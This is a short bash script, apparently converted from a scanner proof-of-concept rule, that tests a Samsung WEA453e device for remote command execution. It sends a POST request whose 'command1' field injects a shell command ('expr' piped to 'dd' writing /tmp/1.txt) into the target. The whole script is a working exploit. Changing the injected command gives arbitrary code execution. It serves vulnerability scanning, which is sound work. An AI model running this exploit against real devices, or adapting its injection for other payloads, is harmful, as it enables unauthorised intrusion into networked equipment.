#!/bin/bash
# Converted from pocs\samsung-wea453e-rce.yml

r1=$(( $RANDOM % (44800 - 40000) + 40000 ))
r2=$(( $RANDOM % (1144800 - 1140000) + 1140000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/(download)/tmp/1.txt" "command1=shell%3Aexpr $r1 - $r2|dd of=/tmp/1.txt
"
